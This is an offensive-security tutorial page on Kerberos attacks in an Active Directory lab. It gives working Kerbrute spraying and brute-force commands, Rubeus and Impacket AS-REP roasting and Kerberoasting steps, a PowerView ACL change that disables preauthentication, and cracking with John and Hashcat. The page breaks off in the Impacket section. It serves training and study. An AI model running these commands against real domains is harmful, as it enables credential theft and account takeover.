---
description: >-
  Kerberos attack notes for Active Directory covering AS-REP Roasting, Kerberoasting, password spraying, Rubeus, Impacket, SPNs, tickets, and Wireshark analysis.
icon: ticket
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---

# Kerberos Attacks

Kerberos-focused Active Directory notes: protocol flow, ticket requests, roasting techniques, SPN abuse, Rubeus workflows, Impacket commands, and traffic analysis.

## Contents

| Topic | Scope |
| --- | --- |
| [Kerberos Protocol](#kerberos-protocol) | Active Directory security notes for Kerberos Protocol, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps. |
| [Key Components](#kerberos-key-components) | Active Directory security notes for Key Kerberos Components, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps. |
| [Kerberos Flow](#general-kerberos-flow) | Active Directory security notes for General Kerberos Flow, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps. |
| [Wireshark Analysis](#kerberos-observation-with-wireshark) | Active Directory security notes for Observing Kerberos with Wireshark, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps. |
| [Kerberos User Enumeration](#kerberos-user-enumeration) | Active Directory security notes for User enumeration with Kerberos, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps. |
| [Kerberos Password Spraying](#password-spraying-with-kerberos) | Active Directory security notes for Password Spraying with Kerberos, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps. |
| [AS-REP Roasting](#as-rep-roasting) | Active Directory security notes for AS-REP Roasting, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps. |
| [AS-REP with Wireshark](#as-rep-roasting-with-wireshark) | Active Directory security notes for AS-REP Roasting with Wireshark, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps. |
| [Rubeus Installation](#rubeus-installation) | Active Directory security notes for Rubeus Installation, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps. |
| [Find AS-REP Users](#enumerate-users-vulnerable-to-as-rep-roasting) | Active Directory security notes for Enumerate users vulnerable to AS-REP Roasting, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps. |
| [AS-REP with Rubeus](#as-rep-roasting-with-rubeus) | Active Directory security notes for AS-REP Roasting with Rubeus, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps. |
| [Enable AS-REP via ACL](#enable-as-rep-vulnerability-via-acl) | Active Directory security notes for Enable AS-REP vulnerability via ACL, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps. |
| [AS-REP from Linux](#as-rep-roasting-from-linux) | Active Directory security notes for AS-REP Roasting from Linux, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps. |
| [TGS-REP / Kerberoasting](#tgs-rep-roasting-or-kerberoasting) | Active Directory security notes for TGS-REP Roasting / Kerberoasting, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps. |
| [Service Account Lab](#service-account-creation-for-lab) | Active Directory security notes for Creating a Service Account for the Lab, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps. |
| [Kerberoasting with Rubeus](#kerberoasting-with-rubeus) | Active Directory security notes for Kerberoasting with Rubeus, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps. |
| [Kerberoasting with Impacket](#kerberoasting-with-impacket) | Active Directory security notes for Kerberoasting with Impacket, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps. |
| [Kerberoasting via SPN](#kerberoasting-via-spn-modification) | Active Directory security notes for Kerberoasting via SPN Modification, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps. |
| [AS-REP vs Kerberoasting](#difference-between-as-rep-roasting-and-kerberoasting) | Active Directory security notes for Difference between AS-REP Roasting and Kerberoasting, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps. |

## Kerberos Protocol <a href="#kerberos-protocol" id="kerberos-protocol"></a>

### Definition <a href="#kerberos-protocol-definition" id="kerberos-protocol-definition"></a>

**Kerberos** is the default authentication protocol in a Windows Active Directory environment.

It is based on a **ticket** system allowing users to prove their identity without sending their password in clear text or repeatedly over the network.

The objective is to enable secure authentication between:

* a user;
* a domain controller;
* a network service or resource.

---

## Key Kerberos Components <a href="#kerberos-key-components" id="kerberos-key-components"></a>

### KDC <a href="#kerberos-key-components-kdc" id="kerberos-key-components-kdc"></a>

The **KDC**, or **Key Distribution Center**, is installed on the domain controller.

It is responsible for issuing Kerberos tickets.

It contains two main components:

* **AS** : Authentication Service ;
* **TGS** : Ticket Granting Service.

### AS — Authentication Service <a href="#kerberos-key-components-as-authentication-service" id="kerberos-key-components-as-authentication-service"></a>

The **AS** is the part of the KDC responsible for initial user authentication.

It occurs when the user connects to the domain.

### TGS — Ticket Granting Service <a href="#kerberos-key-components-tgs-ticket-granting-service" id="kerberos-key-components-tgs-ticket-granting-service"></a>

The **TGS** is the part of the KDC responsible for providing tickets to access specific services.

Service examples:

* SMB share;
* HTTP service;
* MSSQL;
* LDAP;
* CIFS;
* internal application service.

### krbtgt account <a href="#kerberos-key-components-krbtgt-account" id="kerberos-key-components-krbtgt-account"></a>

In Active Directory, a special account is created by default:

```
krbtgt
```

This account is used by the KDC to sign and encrypt certain Kerberos tickets.

It is extremely sensitive because it is related to how Kerberos authentication works in the domain.

<figure><img src="../../.gitbook/assets/{7BBF6600-3664-4149-8F1E-EEF1CFBBD6E6}.png" alt=""><figcaption></figcaption></figure>

---

## General Kerberos Flow <a href="#general-kerberos-flow" id="general-kerberos-flow"></a>

### Step 1 — AS-REQ <a href="#general-kerberos-flow-step-1-as-req" id="general-kerberos-flow-step-1-as-req"></a>

When a user logs in, their client sends a query to the KDC:

```bash
AS-REQ
```

This query corresponds to the initial authentication query.

### Step 2 — AS-REP <a href="#general-kerberos-flow-step-2-as-rep" id="general-kerberos-flow-step-2-as-rep"></a>

If the authentication is valid, the KDC returns a response:

```bash
AS-REP
```

This response notably contains a **TGT**, or **Ticket Granting Ticket**.

The TGT can be seen as a general ticket allowing you to query service tickets.

### Step 3 - TGS-REQ <a href="#general-kerberos-flow-step-3-tgs-req" id="general-kerberos-flow-step-3-tgs-req"></a>

When the user wants to access a resource, for example a network share, he presents his TGT to the KDC.

The client then sends:

```bash
TGS-REQ
```

This request queries a ticket for a specific service.

### Step 4 — TGS-REP <a href="#general-kerberos-flow-step-4-tgs-rep" id="general-kerberos-flow-step-4-tgs-rep"></a>

The KDC checks the TGT and returns a service ticket:

```bash
TGS-REP
```

This ticket is specific to the requested service.

### Step 5 — Access to the resource <a href="#general-kerberos-flow-step-5-access-to-the-resource" id="general-kerberos-flow-step-5-access-to-the-resource"></a>

The client presents the service ticket to the target server.

For example, to access:

```bash
//WS01/C$
```

The client submits a service ticket to server `WS01`.

If the ticket is valid but the user does not have the necessary permissions on the share, authentication may succeed but SMB access will be denied.

---

## Observing Kerberos with Wireshark <a href="#kerberos-observation-with-wireshark" id="kerberos-observation-with-wireshark"></a>

### Observing an authentication <a href="#kerberos-observation-with-wireshark-observing-an-authentication" id="kerberos-observation-with-wireshark-observing-an-authentication"></a>

We open Wireshark, then connect with a user, for example:

```
user1
```

In Wireshark, you can filter Kerberos traffic with:

```
kerberos
```

We then observe the exchanges:

```bash
AS-REQ
AS-REP
TGS-REQ
TGS-REP
```

<figure><img src="../../.gitbook/assets/{BB1E1E17-1E72-4CFA-9A55-5C93C28496AC}.png" alt=""><figcaption></figcaption></figure>

### Example with access to a share without permissions <a href="#kerberos-observation-with-wireshark-example-with-access-to-a-share-without-permissions" id="kerberos-observation-with-wireshark-example-with-access-to-a-share-without-permissions"></a>

From `user2`, we try to access an administrative share:

```
cd //WS01/C$
```

In Wireshark, we can observe:

```
TGS-REQ
TGS-REP
SMB Access Denied
```

<figure><img src="../../.gitbook/assets/{BEAA2E5F-3867-4FF0-8690-E2E5E50AF4F8}.png" alt=""><figcaption></figcaption></figure>

This means that:

1. the user queries a service ticket;
2. the KDC issues the ticket;
3. the ticket is presented to the server;
4. the server refuses access because of SMB or NTFS permissions.

### Ticket and Authenticator <a href="#kerberos-observation-with-wireshark-ticket-and-authenticator" id="kerberos-observation-with-wireshark-ticket-and-authenticator"></a>

When accessing a service, the client generally sends:

* a service ticket;
* an authenticator.

The ticket proves that the KDC authorized access to the service.

The authenticator proves that the client is indeed the one using the ticket.

<figure><img src="../../.gitbook/assets/{1F228000-B616-47CB-B34B-20A5DB584B21}.png" alt=""><figcaption></figcaption></figure>

---

## User enumeration with Kerberos <a href="#kerberos-user-enumeration" id="kerberos-user-enumeration"></a>

### Objective <a href="#kerberos-user-enumeration-objective" id="kerberos-user-enumeration-objective"></a>

Kerberos can be used to check if users exist in the domain.

This technique is useful because the KDC may respond differently depending on whether the user exists or not.

{% embed url="https://github.com/ropnop/kerbrute" %}

### Creating a list of users <a href="#kerberos-user-enumeration-creating-a-list-of-users" id="kerberos-user-enumeration-creating-a-list-of-users"></a>

We create a file:

{% code overflow="wrap" %}
```bash
user1
user2
test1
Administrator
Administrador
jordan
carlos
```
{% endcode %}

### Enumeration with Kerbrute <a href="#kerberos-user-enumeration-enumeration-with-kerbrute" id="kerberos-user-enumeration-enumeration-with-kerbrute"></a>

We use `kerbrute` to check valid users:

{% code overflow="wrap" %}
```bash
kerbrute userenum -d whoami.local --dc dc01.whoami.local usernames.txt
```
{% endcode %}

Result in the lab:

```
user1
user2
Administrador
```

This means that these accounts exist in the domain.

<figure><img src="../../.gitbook/assets/{215733D8-485D-40FF-84C3-034CCFA5C616}.png" alt=""><figcaption></figcaption></figure>

---

## Password Spraying with Kerberos <a href="#password-spraying-with-kerberos" id="password-spraying-with-kerberos"></a>

### Principle <a href="#password-spraying-with-kerberos-principle" id="password-spraying-with-kerberos-principle"></a>

**Password Spraying** consists of testing the same password on several users.

Unlike a classic brute force, we avoid testing many passwords on a single account, which reduces the risk of account locking.

### Password spray with Kerbrute <a href="#password-spraying-with-kerberos-password-spray-with-kerbrute" id="password-spraying-with-kerberos-password-spray-with-kerbrute"></a>

Example with a specific password:

{% code overflow="wrap" %}
```bash
kerbrute passwordspray -d whoami.local --dc dc01.whoami.local usernames.txt 'Password123'
```
{% endcode %}

This command tests the password `Password123` on all users listed in `usernames.txt`.

<figure><img src="../../.gitbook/assets/image (3282).png" alt=""><figcaption></figcaption></figure>

### Brute force on a specific user <a href="#password-spraying-with-kerberos-brute-force-on-a-specific-user" id="password-spraying-with-kerberos-brute-force-on-a-specific-user"></a>

If we want to test several passwords on a specific user:

{% code overflow="wrap" %}
```bash
kerbrute bruteuser -d whoami.local --dc dc01.whoami.local passwords.txt Administrador
```
{% endcode %}

Here, `passwords.txt` contains a password list.

<figure><img src="../../.gitbook/assets/image (3283).png" alt=""><figcaption></figcaption></figure>

### Brute force with user/password pairs <a href="#password-spraying-with-kerberos-brute-force-with-userpassword-pairs" id="password-spraying-with-kerberos-brute-force-with-userpassword-pairs"></a>

We can also use a file containing couples in the format:

```
username:password
```

Example:

```
Administrator:password12345
Jordan:hello1453
user1:Password123
```

Order :

{% code overflow="wrap" %}
```bash
kerbrute bruteforce -d whoami.local --dc dc01.whoami.local user_pw_file.txt
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3284).png" alt=""><figcaption></figcaption></figure>

---

## AS-REP Roasting <a href="#as-rep-roasting" id="as-rep-roasting"></a>

### Principle <a href="#as-rep-roasting-principle" id="as-rep-roasting-principle"></a>

**AS-REP Roasting** is a technique targeting Active Directory accounts configured with the option:

```bash
Do not require Kerberos preauthentication
```

The response contains data encrypted with a key derived from the user's password.

This data can then be attacked offline with a tool like John the Ripper or Hashcat.

### Simplified diagram <a href="#as-rep-roasting-simplified-diagram" id="as-rep-roasting-simplified-diagram"></a>

{% code overflow="wrap" %}
```bash
Attacker
   │
   ├── AS-REQ to the KDC
   │
   └── AS-REP encrypted with a key derived from the user's password
                    │
                    └── Offline cracking
```
{% endcode %}

### Why it's dangerous <a href="#as-rep-roasting-why-its-dangerous" id="as-rep-roasting-why-its-dangerous"></a>

This attack is dangerous because:

* it does not necessarily require valid credentials;
* it can be carried out remotely against the KDC;
* cracking is performed offline;
* it strongly depends on the strength of the user's password.

---

## AS-REP Roasting with Wireshark <a href="#as-rep-roasting-with-wireshark" id="as-rep-roasting-with-wireshark"></a>

### Manual observation <a href="#as-rep-roasting-with-wireshark-manual-observation" id="as-rep-roasting-with-wireshark-manual-observation"></a>

In the lab, we can capture traffic with Wireshark during an authentication attempt.

We observe in particular:

```bash
AS-REQ
AS-REP
```

<figure><img src="../../.gitbook/assets/{6132E58F-EE11-4BDC-A7C9-F04B2A124A4F}.png" alt=""><figcaption></figcaption></figure>

In the Kerberos package, we can analyze:

```bash
padata
padata-value
cipher
salt
```

<figure><img src="../../.gitbook/assets/{FEB3F6F8-0F32-44F5-9C43-D4FFD878F4A4}.png" alt=""><figcaption></figcaption></figure>

These values ​​can be used to reconstruct a hash in a format compatible with John or Hashcat.

<figure><img src="../../.gitbook/assets/{4BA06317-6918-4F5C-90EE-37E8215F8BDA}.png" alt=""><figcaption></figcaption></figure>

### Format Hashcat 19900 <a href="#as-rep-roasting-with-wireshark-format-hashcat-19900" id="as-rep-roasting-with-wireshark-format-hashcat-19900"></a>

For certain cases related to Kerberos pre-auth, Hashcat can use the mode:

```
19900
```

{% embed url="https://hashcat.net/wiki/doku.php?id=example_hashes" %}

<figure><img src="../../.gitbook/assets/{86797DC1-24E5-4962-A4EC-EE071997E113}.png" alt=""><figcaption></figcaption></figure>

Example structure:

```
$krb5pa$18$user$DOMAIN$SALT$CIPHER
```

Example adapted to the lab:

{% code overflow="wrap" %}
```bash
$krb5pa$18$Administrador$WHOAMI.LOCAL$WIN-D4TRD7S7IHPAdministrador$96c289009b05181bfd32062962740b1b1ce5f74eb12e0266cde74e81094661addab08c0c1a178882c91a0ed89ae4e0e68d2820b9cce69770
```
{% endcode %}

Then, we can run John:

{% code overflow="wrap" %}
```bash
john --wordlist=passwords.txt hash
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3285).png" alt=""><figcaption></figcaption></figure>

---

## Rubeus Installation <a href="#rubeus-installation" id="rubeus-installation"></a>

### Objective <a href="#rubeus-installation-objective" id="rubeus-installation-objective"></a>

**Rubeus** is a Windows tool used to interact with Kerberos.

{% embed url="https://github.com/GhostPack/Rubeus#compile-instructions" %}

It can notably be used to perform:

* AS-REP Roasting;
* Kerberoasting;
* ticket manipulation;
* Kerberos information extraction;
* ticket requests.

### Compilation <a href="#rubeus-installation-compilation" id="rubeus-installation-compilation"></a>

In your lab, Rubeus is compiled with:

```
Visual Studio 2019
```

General steps:

1. installer Visual Studio 2019 ;
2. install the necessary .NET components;
3. open the Rubeus project in Visual Studio;
4. compile the project;
5. retrieve the generated executable.

{% embed url="https://visualstudio.microsoft.com/thank-you-downloading-visual-studio/" %}

Exit path in your lab:

```bash
C:/Users/user1/Desktop/Rubeus-master/Rubeus/bin/Debug/Rubeus.exe
```

<figure><img src="../../.gitbook/assets/{335B9171-D1AA-4C9A-90FE-C460EFCBCEAE}.png" alt=""><figcaption></figcaption></figure>

### Functional test <a href="#rubeus-installation-functional-test" id="rubeus-installation-functional-test"></a>

Before execution, in the lab, the antivirus can block the tool.

Test :

{% code overflow="wrap" %}
```bash
.\Rubeus.exe -h
```
{% endcode %}

If the help output is displayed, the tool is working correctly.

<figure><img src="../../.gitbook/assets/{6EE80D8A-929C-4F0F-89EE-1DD3C8402E91}.png" alt=""><figcaption></figcaption></figure>

---

## Enumerate users vulnerable to AS-REP Roasting <a href="#enumerate-users-vulnerable-to-as-rep-roasting" id="enumerate-users-vulnerable-to-as-rep-roasting"></a>

### With PowerView <a href="#enumerate-users-vulnerable-to-as-rep-roasting-with-powerview" id="enumerate-users-vulnerable-to-as-rep-roasting-with-powerview"></a>

To find users who do not require Kerberos preauthentication:

{% code overflow="wrap" %}
```powershell
Get-DomainUser -PreauthNotRequired
```
{% endcode %}

These users have the `userAccountControl` attribute configured with the option:

```
DONT_REQ_PREAUTH
```

<figure><img src="../../.gitbook/assets/{178E5BDD-629C-4361-BCD7-3A770B201F39}.png" alt=""><figcaption></figcaption></figure>

### Example in the lab <a href="#enumerate-users-vulnerable-to-as-rep-roasting-example-in-the-lab" id="enumerate-users-vulnerable-to-as-rep-roasting-example-in-the-lab"></a>

In your lab, a vulnerable user is:

```bash
Bobette.Lauryn@whoami.local
```

To make cracking faster in the lab, its password is changed to:

```bash
Password$
```

---

## AS-REP Roasting with Rubeus <a href="#as-rep-roasting-with-rubeus" id="as-rep-roasting-with-rubeus"></a>

### Launch the attack <a href="#as-rep-roasting-with-rubeus-launch-the-attack" id="as-rep-roasting-with-rubeus-launch-the-attack"></a>

With Rubeus:

{% code overflow="wrap" %}
```powershell
.\Rubeus.exe asreproast /format:john /outfile:hash.john
```
{% endcode %}

This command:

* seeks out vulnerable users;
* retrieves AS-REP responses;
* saves them in John format;
* writes the result to `hash.john`.

<figure><img src="../../.gitbook/assets/{CBA4A04C-5DC4-454E-98AD-B3D69E347091}.png" alt=""><figcaption></figcaption></figure>

### Expected result <a href="#as-rep-roasting-with-rubeus-expected-result" id="as-rep-roasting-with-rubeus-expected-result"></a>

Rubeus returns several vulnerable users, for example:

{% code overflow="wrap" %}
```
$krb5asrep$bobette.lauryn@whoami.local:898399AE70C461760F51AF9158FA9253$9C56E7073EBD6C9DB6D38CD3D1EFEAC6F6C57EA5D5F4B8E3C0A274462AB96A46576C740021A8AF52456543AB9680D9C5154190D9210243E76AD27AB829DEB30C148A2AAC8E019C476B8710A4436B52DD531DB80A47A0D736BCDF771B475C636DA97059A6A7E0393A08EA1FCC6E9687E69CB590B936E391FCAD2222FA6F95CD6CED2C3AD67413E274453E7446A8FF8E5082CDF2EBB1C02FE38B26CE611F6A4F2FCE0DFD0DD3592A43479AF0A008674F2D4AA29064C9C94742A23685CC816F53E0F4CCC8D578EFE980F7E57A063DE2A24B1E35FB5F7B2601B30F67C6FDB3B4F331AE86542044439947C0A4039D

$krb5asrep$kaye.harri@whoami.local:90C90B315354E43708428470BD528EE8$0A3C9AC81C525EF88535AB3B23CA29EA92FC4548FC2A6754713A0DE6E5993FB7F3143F904488F0C3D869210C66933DB6451C920C49C263FEF8D9A8FA799313A1670CBB2464B3BB9675526B53B91213D036271C1EB51FDF2EF31503D502F97274DEC272D8AF8154E1ED2817CF868C3BC84B610886692EEFB9C26FA258CB58207236CC09BBBFA2620F0540FF28AFA463E87D661AB8810B7235D2255166A16A45E3C5C467AF4E0F50183D79CA95AEBCADF74DBECF7F13F2E3B2BF5B439BC4256A25670981A089E897D47F2FE161E6FECB590F639A12B7674D40C2AE44A6523CD8F656F7F077F22ADDB93F86941C

$krb5asrep$carolyne.gweneth@whoami.local:FB6E719F504D35A6188207BE9954E214$164723BF993D624E89A5A118FC9BB7CBBE5E94DB5CC22C5CE7C702CA44BBBFB22399BB84988363558BAA58D12FC4CD2FCA31C69DC4543C51E3E50587A5318B32C468224AE8B37709DD7323F7F8781D7A598C1F42FA9E6D6141877A03911627462A1F5744519DE6E7F3C25BF5B55C3A8905373840582E1822D81293D16321A3BAC636CD98B737D3608B0DBBBCA38B78E8D06C741B2FDA54F3EB565ABD3AAD80CE59C990A0344DBBB88F78B85B0CEF2A9FEE526B841DA013C5385E1AB7D340F8A5AECFC609CD75019C5332D3FE59F8EE8ADC6FC33BDBCF2FADC536B7EC28C037B5D4E86BF13A36A6364EF153E9
```
{% endcode %}

### Crack with John <a href="#as-rep-roasting-with-rubeus-crack-with-john" id="as-rep-roasting-with-rubeus-crack-with-john"></a>

Run John:

{% code overflow="wrap" %}
```bash
john hash
```
{% endcode %}

Or with a wordlist:

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt hash
```

<figure><img src="../../.gitbook/assets/{E149B49E-A9ED-417B-A3E5-3915B53EB5B2}.png" alt=""><figcaption></figcaption></figure>

---

## Enable AS-REP vulnerability via ACL <a href="#enable-as-rep-vulnerability-via-acl" id="enable-as-rep-vulnerability-via-acl"></a>

### Principle <a href="#enable-as-rep-vulnerability-via-acl-principle" id="enable-as-rep-vulnerability-via-acl-principle"></a>

In some cases, a user does not have the `Do not require Kerberos preauthentication` option.

But if we have write rights on this user, for example:

```bash
GenericAll
GenericWrite
WriteAllProperties
```

we can modify its attribute `userAccountControl`.

<figure><img src="../../.gitbook/assets/{FAC8EB71-B662-4726-80F7-FD8BCC583B8E}.png" alt=""><figcaption></figcaption></figure>

### Example with `astrid.niki` <a href="#enable-as-rep-vulnerability-via-acl-example-with-astridniki" id="enable-as-rep-vulnerability-via-acl-example-with-astridniki"></a>

The user `user1` has write permission on:

```bash
astrid.niki
```

We then activate the `DONT_REQ_PREAUTH` option with PowerView:

{% code overflow="wrap" %}
```powershell
Set-DomainObject -Identity astrid.niki -XOR @{useraccountcontrol=4194304}
```
{% endcode %}

<figure><img src="../../.gitbook/assets/{771DF3D4-D4B7-4E41-91EA-1D62ABE0982B}.png" alt=""><figcaption></figcaption></figure>

### Restart AS-REP Roasting <a href="#enable-as-rep-vulnerability-via-acl-restart-as-rep-roasting" id="enable-as-rep-vulnerability-via-acl-restart-as-rep-roasting"></a>

After modification, the user appears in the results:

{% code overflow="wrap" %}
```powershell
.\Rubeus.exe asreproast /format:john /outfile:hash.john
```
{% endcode %}

<figure><img src="../../.gitbook/assets/{712BE102-1190-4BE4-99C1-41C50FD86EBD}.png" alt=""><figcaption></figcaption></figure>

Then we crack the hash:

{% code overflow="wrap" %}
```bash
john hash
```
{% endcode %}

<figure><img src="../../.gitbook/assets/{35435421-ED88-441E-8AAA-A349A919BD98}.png" alt=""><figcaption></figcaption></figure>

---

## AS-REP Roasting from Linux <a href="#as-rep-roasting-from-linux" id="as-rep-roasting-from-linux"></a>

### Creating a list of users <a href="#as-rep-roasting-from-linux-creating-a-list-of-users" id="as-rep-roasting-from-linux-creating-a-list-of-users"></a>

We create a file:

{% code overflow="wrap" %}
```bash
user1
user2
beverlie.carmel
Administrador
astrid.niki
```
{% endcode %}

### Verification with Kerbrute <a href="#as-rep-roasting-from-linux-verification-with-kerbrute" id="as-rep-roasting-from-linux-verification-with-kerbrute"></a>

{% code overflow="wrap" %}
```bash
kerbrute userenum -d whoami.local --dc dc01.whoami.local users
```
{% endcode %}

In Wireshark, we can observe that classic users query preauthentication, while `astrid.niki` can return a usable response.

<figure><img src="../../.gitbook/assets/{90DC9C2A-5DC2-4429-B0C8-D66B1D4FE906}.png" alt=""><figcaption></figcaption></figure>

{% code overflow="wrap" %}
```bash
fba3c5e54d99add970100f90d1de4f0838e6dc3338dad6eace2abdb8f808d895c619a11291ca8e1b0bd9a914bb2c36b306b471bce9e84db1fe348df08287e76d07857f9633222f19e8a5912cd88ce2cec025b0bcc04f81c35ca215df43e366de5270b0b4ad6188311402e058efc7a0e967c2235f97c74c4e0c0fdf072cb41e04496f53cfebe36e25538027c092469b3415f7493017a7824c71d73fcc7f2da6f04555393356e6204277ef74d15d081401bc0dc8498df074e14607c276da9e05314102eeae6f676d26c91312018cf03d25387c4fe197892cf14f7010609c78d55f4c3b0abb665e261001ff1c9ea0d6ff36749d6dc3673e2ab3d0114ec33b905114affe735543051a356ba87fb615a8a281
```
{% endcode %}

<figure><img src="../../.gitbook/assets/{FD219DD9-AE79-4FF9-9A7D-FE382A0FDD36}.png" alt=""><figcaption></figcaption></figure>

### Automated mining with GetNPUsers <a href="#as-rep-roasting-from-linux-automated-mining-with-getnpusers" id="as-rep-roasting-from-linux-automated-mining-with-getnpusers"></a>

Impacket's `GetNPUsers.py` tool automates AS-REP Roasting.

Without valid credentials:

{% code overflow="wrap" %}
```bash
GetNPUsers.py whoami.local/ -dc-ip 172.16.0.100 -users users -format john -outputfile asrep2.hash
```
{% endcode %}

This command:

* reads users from file `users`;
* contacts the domain controller;
* recovers AS-REP hashes from vulnerable accounts;
* save the result in John format.

<figure><img src="../../.gitbook/assets/{D19780C9-E5A1-4276-B4B9-C422E4CAD6ED}.png" alt=""><figcaption></figcaption></figure>

{% code overflow="wrap" %}
```powershell
$krb5asrep$astrid.niki@WHOAMI.LOCAL:bc9843638ed7c638b55662f327b2540f$a8fb43644825579cd42a645a07f8d90518ca48a637803277bea0af640a3c21ce529f9d4c560084c765b0b64437d57b3d9fa5271d3efd026633bb8d9b5ccafa07d8e52682437b74f69e72307884cbd2b35fa3a3c6fa3cc236ed6d01d7ae125ec5b0e94f3f2e9143c170bd95dc3cebad2e60c5edf2eb7d3b873f2084aaf1661aa66693d0c51b0080f61fa04801a59fef0c356b212e541e036a40e67ca5e30a12e6ae8bbc54dac3144e815635f0c5785c27b39e9a5cdc3c653f46cc9ebaf59ddcc5ebee06ab7b7057fa27189a8c502e8db8d19c83d493b43ba80b08629ff7e26be9241bd75aec33824f2b484c5d
```
{% endcode %}

### Crack with Hashcat <a href="#as-rep-roasting-from-linux-crack-with-hashcat" id="as-rep-roasting-from-linux-crack-with-hashcat"></a>

For Hashcat, Kerberos AS-REP mode is 18200:

{% code overflow="wrap" %}
```bash
hashcat -m 18200 hash /usr/share/wordlists/rockyou.txt
```
{% endcode %}

### Crack with John <a href="#as-rep-roasting-from-linux-crack-with-john" id="as-rep-roasting-from-linux-crack-with-john"></a>

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt asrep2.hash
```

<figure><img src="../../.gitbook/assets/{883A4EBA-A2A7-4D26-A1EC-0FDCAB08045C}.png" alt=""><figcaption></figcaption></figure>

### With valid credentials <a href="#as-rep-roasting-from-linux-with-valid-credentials" id="as-rep-roasting-from-linux-with-valid-credentials"></a>

If you have the credentials of a domain user, you can also query roastable AS-REPs for the users concerned:

{% code overflow="wrap" %}
```bash
GetNPUsers.py whoami.local/user1:Password123 -dc-ip 172.16.0.100 -format john -outputfile asrep2.hash
```
{% endcode %}

<figure><img src="../../.gitbook/assets/{E0F44248-8E0E-422C-A72D-AF4116CBFC43}.png" alt=""><figcaption></figcaption></figure>

---

## TGS-REP Roasting / Kerberoasting <a href="#tgs-rep-roasting-or-kerberoasting" id="tgs-rep-roasting-or-kerberoasting"></a>

### Principle <a href="#tgs-rep-roasting-or-kerberoasting-principle" id="tgs-rep-roasting-or-kerberoasting-principle"></a>

**Kerberoasting** involves querying Kerberos service tickets for accounts with an **SPN**, then attempting to break the encrypted portion of the ticket offline.

An **SPN**, or **Service Principal Name**, associates a service with an Active Directory account.

SPN examples:

{% code overflow="wrap" %}
```bash
HTTP/webserver.whoami.local
MSSQLSvc/sql01.whoami.local
CIFS/ws01.whoami.local
MailSrv/MS01.corp.local
```
{% endcode %}

### Objective <a href="#tgs-rep-roasting-or-kerberoasting-objective" id="tgs-rep-roasting-or-kerberoasting-objective"></a>

The goal of Kerberoasting is to target service accounts.

If the service account password is weak, the recovered ticket may be cracked offline.

### Check a computer's SPNs <a href="#tgs-rep-roasting-or-kerberoasting-check-a-computers-spns" id="tgs-rep-roasting-or-kerberoasting-check-a-computers-spns"></a>

With PowerView:

{% code overflow="wrap" %}
```bash
Get-NetComputer -Identity WS01
```
{% endcode %}

We can see default SPNs like:

{% code overflow="wrap" %}
```powershell
RestrictedKrbHost/WS01
HOST/WS01
RestrictedKrbHost/WS01.whoami.local
HOST/WS01.whoami.local
```
{% endcode %}

<figure><img src="../../.gitbook/assets/{803A3F8F-A1C7-4D8B-BDB3-664CA62B4858}.png" alt=""><figcaption></figcaption></figure>

---

## Creating a Service Account for the Lab <a href="#service-account-creation-for-lab" id="service-account-creation-for-lab"></a>

### Creation of the SPN <a href="#service-account-creation-for-lab-creation-of-the-spn" id="service-account-creation-for-lab-creation-of-the-spn"></a>

In your lab, we create a service user:

```bash
MailSrv
```

Then we associate an SPN with it:

{% code overflow="wrap" %}
```bash
setspn -S MailSrv/MS01.corp.local MailSrv
```
{% endcode %}

### Check SPN <a href="#service-account-creation-for-lab-check-spn" id="service-account-creation-for-lab-check-spn"></a>

With PowerView:

```bash
Get-NetUser -Identity MailSrv | select serviceprincipalname
```

Result :

> MailSrv/MS01.corp.local

### List all users with SPN <a href="#service-account-creation-for-lab-list-all-users-with-spn" id="service-account-creation-for-lab-list-all-users-with-spn"></a>

{% code overflow="wrap" %}
```bash
Get-NetUser -SPN
```
{% endcode %}

This command returns users with an SPN, therefore potentially kerberoastable.

<figure><img src="../../.gitbook/assets/{5C21CEC0-80B0-412A-8A08-04681A90176B}.png" alt=""><figcaption></figcaption></figure>

---

## Kerberoasting with Rubeus <a href="#kerberoasting-with-rubeus" id="kerberoasting-with-rubeus"></a>

### Launch Kerberoast <a href="#kerberoasting-with-rubeus-launch-kerberoast" id="kerberoasting-with-rubeus-launch-kerberoast"></a>

From a user session, for example `user1`, we launch:

{% code overflow="wrap" %}
```bash
.\Rubeus.exe kerberoast
```
{% endcode %}

Rubeus requests TGS tickets for accounts with SPNs and returns hashes that can be cracked offline.

<figure><img src="../../.gitbook/assets/{655421C0-BD2F-40A7-A1CC-E95C5E25F2B4}.png" alt=""><figcaption></figcaption></figure>

---

## Kerberoasting with Impacket <a href="#kerberoasting-with-impacket" id="kerberoasting-with-impacket"></a>

### Use GetUserSPNs <a href="#kerberoasting-with-impacket-use-getuserspns" id="kerberoasting-with-impacket-use-getuserspns"></a>

With valid credentials:

{% code overflow="wrap" %}
```bash
